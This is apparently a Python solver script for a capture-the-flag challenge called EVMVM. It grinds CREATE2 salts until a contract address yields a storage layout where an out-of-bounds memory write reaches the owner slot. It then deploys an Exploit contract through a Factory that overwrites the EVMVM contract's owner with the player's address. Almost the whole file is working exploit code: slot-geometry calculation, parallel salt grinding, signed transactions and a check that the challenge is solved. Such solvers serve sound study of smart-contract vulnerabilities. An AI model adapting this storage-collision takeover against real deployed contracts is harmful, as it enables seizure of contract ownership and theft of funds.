#!/usr/bin/env python3
"""
EVMVM challenge solver — CREATE2 approach.

Instead of grinding EOA keys (which requires expensive secp256k1 EC operations),
we use a Factory contract deployed via CREATE2, grinding only keccak hashes
(~5x faster per iteration).

The Exploit contract is deployed via CREATE2 with a salt we control. In its
constructor it computes its own storage geometry (from address(this)), calls
create_user(), then runs the ALLOC+WRITE+PUSH payload to overwrite owner = PLAYER.

Usage:
  python3 solve2.py
  python3 solve2.py <rpc_url> <private_key> <challenge_address>
  python3 solve2.py [--grind N] [--workers W]
  python3 solve2.py <rpc_url> <private_key> <challenge_address> [--grind N] [--workers W]
"""

from __future__ import annotations

import json
import os
import secrets
import sys
import multiprocessing as mp
import warnings
from pathlib import Path
from dataclasses import dataclass

from eth_account import Account
from eth_utils import keccak, to_checksum_address

try:
    from requests import RequestsDependencyWarning
    warnings.filterwarnings("ignore", category=RequestsDependencyWarning)
except Exception:
    pass

# ── constants ──────────────────────────────────────────────────────────────────
MAPPING_SLOT_USER_DATA = 3
MAX_MEM_LEN = (1 << 224) - 1

DEFAULT_RPC_URL        = "http://localhost:8545"
DEFAULT_CHALLENGE_ADDR = "0x67f3f393260408e55644B357eaaAbbEd1891F68F"
DEFAULT_GRIND          = 5_000_000
DEFAULT_WORKERS        = max((mp.cpu_count() or 1) - 1, 1)
PRIVATE_KEY_ENV_VAR    = "CTF_PLAYER_PRIVATE_KEY"
RPC_URL_ENV_VAR        = "CTF_RPC_URL"

# Load compiled artifacts (relative to this script)
BASE = Path(__file__).parent
FACTORY_ARTIFACT = BASE / "out/Factory.sol/Factory.json"
EXPLOIT_ARTIFACT = BASE / "out/Exploit.sol/Exploit.json"

CHALLENGE_ABI = [
    {"name": "PLAYER",   "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "evmvm",    "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "isSolved", "type": "function", "stateMutability": "view", "inputs": [], "outputs": [{"type": "bool"}]},
]

EVMVM_ABI = [
    {"name": "owner",          "type": "function", "stateMutability": "view",      "inputs": [],                                "outputs": [{"type": "address"}]},
    {"name": "total_users",    "type": "function", "stateMutability": "view",      "inputs": [],                                "outputs": [{"type": "uint256"}]},
    {"name": "is_initialised", "type": "function", "stateMutability": "view",      "inputs": [{"name": "user", "type": "address"}], "outputs": [{"type": "bool"}]},
    {"name": "create_user",    "type": "function", "stateMutability": "payable",   "inputs": [],                                "outputs": []},
    {"name": "run",            "type": "function", "stateMutability": "nonpayable","inputs": [{"name": "input", "type": "bytes"}], "outputs": []},
]


# ── geometry helpers ────────────────────────────────────────────────────────────

def u256(x: int) -> int:
    return x & ((1 << 256) - 1)


def user_slots(addr_bytes: bytes) -> tuple[int, int, int, int]:
    """Return (stack_len_slot, mem_len_slot, ds_stack, ds_mem) for a 20-byte address."""
    key = int.from_bytes(addr_bytes, "big")
    base = int.from_bytes(
        keccak(key.to_bytes(32, "big") + MAPPING_SLOT_USER_DATA.to_bytes(32, "big")), "big"
    )
    stack_len_slot = u256(base + 1)
    mem_len_slot   = u256(base + 2)
    ds_stack = int.from_bytes(keccak(stack_len_slot.to_bytes(32, "big")), "big")
    ds_mem   = int.from_bytes(keccak(mem_len_slot.to_bytes(32, "big")),   "big")
    return stack_len_slot, mem_len_slot, ds_stack, ds_mem


def is_suitable(addr_bytes: bytes) -> bool:
    stack_len_slot, _, _, ds_mem = user_slots(addr_bytes)
    offset = u256(stack_len_slot - ds_mem)
    cap = min(MAX_MEM_LEN, (1 << 256) - 1 - ds_mem)
    return offset + 1 <= cap


# ── CREATE2 address prediction ──────────────────────────────────────────────────

def create2_addr(factory_bytes: bytes, salt: bytes, initcode_hash: bytes) -> bytes:
    """Return the 20-byte CREATE2 address."""
    pre = b"\xff" + factory_bytes + salt + initcode_hash
    return keccak(pre)[12:]


# ── grinding ────────────────────────────────────────────────────────────────────

@dataclass
class SaltResult:
    salt: bytes
    address: str  # checksum


def grind_worker(
    factory_bytes: bytes,
    initcode_hash: bytes,
    tries: int,
    out_q: mp.Queue,
    stop_evt: mp.Event,
    batch: int = 5000,
) -> None:
    checked = 0
    while checked < tries and not stop_evt.is_set():
        n = min(batch, tries - checked)
        for _ in range(n):
            salt = secrets.token_bytes(32)
            addr = create2_addr(factory_bytes, salt, initcode_hash)
            if is_suitable(addr):
                out_q.put(("found", salt.hex(), addr.hex()))
                stop_evt.set()
                return
        checked += n
        out_q.put(("progress", n))
    out_q.put(("done", checked))


def grind_parallel(
    factory_bytes: bytes,
    initcode_hash: bytes,
    max_tries: int,
    workers: int,
) -> SaltResult | None:
    workers = max(workers, 1)
    per = max_tries // workers
    rem = max_tries % workers
    tries_per = [per + (1 if i < rem else 0) for i in range(workers)]
    tries_per = [t for t in tries_per if t > 0]

    ctx = mp.get_context("spawn")
    out_q: mp.Queue = ctx.Queue()
    stop_evt: mp.Event = ctx.Event()
    procs = []
    for t in tries_per:
        p = ctx.Process(target=grind_worker, args=(factory_bytes, initcode_hash, t, out_q, stop_evt))
        p.start()
        procs.append(p)

    checked = 0
    found: SaltResult | None = None
    target = sum(tries_per)
    try:
        while checked < target and found is None:
            kind, *rest = out_q.get()
            if kind == "progress":
                checked += int(rest[0])
                if checked % 200_000 < 5000:
                    print(f"    tried {checked:,}/{target:,} salts...")
            elif kind == "done":
                checked += int(rest[0])
            elif kind == "found":
                salt_hex, addr_hex = rest
                found = SaltResult(
                    salt=bytes.fromhex(salt_hex),
                    address=to_checksum_address("0x" + addr_hex),
                )
    finally:
        stop_evt.set()
        for p in procs:
            p.join(timeout=0.5)
            if p.is_alive():
                p.terminate()
        for p in procs:
            p.join()
    return found


# ── transaction helpers ─────────────────────────────────────────────────────────

def send_tx(w3, sender, to: str, data: bytes, value: int = 0) -> str:
    tx = {
        "from": sender.address,
        "to": to_checksum_address(to),
        "nonce": w3.eth.get_transaction_count(sender.address),
        "value": value,
        "data": data,
        "gas": 3_000_000,
        "gasPrice": w3.eth.gas_price,
    }
    signed = sender.sign_transaction(tx)
    txh = w3.eth.send_raw_transaction(signed.raw_transaction)
    rcpt = w3.eth.wait_for_transaction_receipt(txh)
    if rcpt.status != 1:
        raise RuntimeError(f"reverted: {txh.hex()}")
    return txh.hex()


def send_create(w3, sender, data: bytes, value: int = 0) -> tuple[str, str]:
    """Deploy a contract. Returns (txhash, contract_address)."""
    tx = {
        "from": sender.address,
        "nonce": w3.eth.get_transaction_count(sender.address),
        "value": value,
        "data": data,
        "gas": 3_000_000,
        "gasPrice": w3.eth.gas_price,
    }
    signed = sender.sign_transaction(tx)
    txh = w3.eth.send_raw_transaction(signed.raw_transaction)
    rcpt = w3.eth.wait_for_transaction_receipt(txh)
    if rcpt.status != 1:
        raise RuntimeError(f"reverted deploy: {txh.hex()}")
    return txh.hex(), rcpt.contractAddress


# ── arg parsing ─────────────────────────────────────────────────────────────────

def parse_args(argv: list[str]) -> tuple[str, str, str, int, int]:
    rpc = os.environ.get(RPC_URL_ENV_VAR, DEFAULT_RPC_URL)
    priv = os.environ.get(PRIVATE_KEY_ENV_VAR)
    chall = DEFAULT_CHALLENGE_ADDR
    grind = DEFAULT_GRIND
    workers = DEFAULT_WORKERS

    positional = []
    i = 1
    while i < len(argv):
        if argv[i] == "--grind":
            grind = int(argv[i + 1]); i += 2
        elif argv[i] == "--workers":
            workers = int(argv[i + 1]); i += 2
        else:
            positional.append(argv[i]); i += 1

    if len(positional) == 3:
        rpc, priv, chall = positional
    elif len(positional) != 0 or not priv:
        print(
            f"{__doc__}\nEnvironment:\n"
            f"  {PRIVATE_KEY_ENV_VAR}=0x...  # required when private_key is omitted\n"
            f"  {RPC_URL_ENV_VAR}=http://... # optional override for the default RPC placeholder"
        )
        sys.exit(1)

    return rpc, priv, chall, grind, workers


# ── main ────────────────────────────────────────────────────────────────────────

def main() -> None:
    rpc_url, player_priv, challenge_addr, grind_count, workers = parse_args(sys.argv)

    from web3 import Web3

    # Load compiled bytecodes
    with open(FACTORY_ARTIFACT) as f:
        factory_bytecode = bytes.fromhex(json.load(f)["bytecode"]["object"][2:])
    with open(EXPLOIT_ARTIFACT) as f:
        exploit_abi_data = json.load(f)
        exploit_bytecode_hex = exploit_abi_data["bytecode"]["object"][2:]
        exploit_abi = exploit_abi_data["abi"]

    w3 = Web3(Web3.HTTPProvider(rpc_url))
    if not w3.is_connected():
        raise RuntimeError("cannot connect to RPC")

    player_acct = Account.from_key(player_priv)
    player_addr = Web3.to_checksum_address(player_acct.address)

    challenge = w3.eth.contract(address=to_checksum_address(challenge_addr), abi=CHALLENGE_ABI)
    evmvm_addr = to_checksum_address(challenge.functions.evmvm().call())
    evmvm = w3.eth.contract(address=evmvm_addr, abi=EVMVM_ABI)

    chain_id = w3.eth.chain_id
    expected_player = to_checksum_address(challenge.functions.PLAYER().call())
    solved_before = challenge.functions.isSolved().call()

    print(f"[*] Connected chain_id={chain_id}")
    print(f"[*] Player addr        : {player_addr}")
    print(f"[*] Challenge PLAYER   : {expected_player}")
    print(f"[*] EVMVM              : {evmvm_addr}")
    print(f"[*] Solved before      : {solved_before}")
    print(f"[*] EVMVM total_users  : {evmvm.functions.total_users().call()}")

    if solved_before:
        return

    if player_addr != expected_player:
        raise RuntimeError("private key does not match Challenge.PLAYER")

    if evmvm.functions.total_users().call() != 0:
        raise RuntimeError("total_users != 0; cannot create user")

    # ── Step 1: Deploy Factory ──────────────────────────────────────────────────
    factory_addr = None
    # Check if already deployed (by checking nonce — Factory is nonce-0 deploy)
    nonce = w3.eth.get_transaction_count(player_addr)
    if nonce == 0:
        print("[*] Deploying Factory contract...")
        txh, factory_addr = send_create(w3, player_acct, factory_bytecode)
        print(f"[+] Factory deployed at {factory_addr} (tx {txh})")
    else:
        # Recompute factory address from player nonce 0
        from eth_utils import keccak as eth_keccak
        import rlp
        encoded = rlp.encode([bytes.fromhex(player_addr[2:]), 0])
        factory_addr = to_checksum_address("0x" + eth_keccak(encoded)[12:].hex())
        print(f"[*] Factory already deployed at {factory_addr} (inferred from nonce 0)")

    factory_bytes = bytes.fromhex(factory_addr[2:])

    # ── Step 2: Compute Exploit initcode with constructor args ──────────────────
    # The Exploit constructor takes (address evmvm_addr, address player).
    # ABI-encode constructor args and append to bytecode.
    exploit_contract = w3.eth.contract(abi=exploit_abi, bytecode="0x" + exploit_bytecode_hex)
    exploit_initcode = bytes.fromhex(
        exploit_contract.constructor(evmvm_addr, player_addr).data_in_transaction[2:]
    )
    initcode_hash = keccak(exploit_initcode)

    print(f"[*] Exploit initcode   : {len(exploit_initcode)} bytes")
    print(f"[*] Initcode hash      : 0x{initcode_hash.hex()}")

    # ── Step 3: Grind salt ──────────────────────────────────────────────────────
    print(f"[*] Grinding up to {grind_count:,} salts with {workers} workers (keccak-only)...")
    result = grind_parallel(factory_bytes, initcode_hash, grind_count, workers)

    if result is None:
        print(f"[!] No suitable salt found in {grind_count:,} tries.")
        print(f"    Re-run with a larger --grind N value.")
        sys.exit(3)

    print(f"[+] Found salt: 0x{result.salt.hex()}")
    print(f"[+] Exploit address: {result.address}")

    # Verify geometry
    addr_b = bytes.fromhex(result.address[2:])
    stack_len_slot, _, ds_stack, ds_mem = user_slots(addr_b)
    offset = u256(stack_len_slot - ds_mem)
    forged_len = u256(-ds_stack)
    print(f"[*] offset      = 0x{offset:064x}")
    print(f"[*] forged_len  = 0x{forged_len:064x}")
    assert is_suitable(addr_b), "geometry check failed after grinding!"

    # ── Step 4: Deploy Exploit via Factory ─────────────────────────────────────
    print("[*] Deploying Exploit contract via Factory (this runs the exploit atomically)...")
    factory_contract = w3.eth.contract(address=to_checksum_address(factory_addr), abi=[
        {"name": "deploy", "type": "function", "stateMutability": "nonpayable",
         "inputs": [{"name": "salt", "type": "bytes32"}, {"name": "initcode", "type": "bytes"}],
         "outputs": [{"type": "address"}]},
    ])
    deploy_data = factory_contract.encode_abi("deploy", args=[result.salt, exploit_initcode])
    txh = send_tx(w3, player_acct, factory_addr, bytes.fromhex(deploy_data[2:]))
    print(f"[+] Exploit deploy tx: {txh}")

    # ── Step 5: Verify ─────────────────────────────────────────────────────────
    owner_after = evmvm.functions.owner().call()
    solved_after = challenge.functions.isSolved().call()
    print(f"[*] EVMVM owner after : {owner_after}")
    print(f"[*] Solved after      : {solved_after}")

    if not solved_after:
        raise RuntimeError("exploit deployed but challenge not solved — check geometry/payload")

    print("[+] Challenge solved!")


if __name__ == "__main__":
    main()
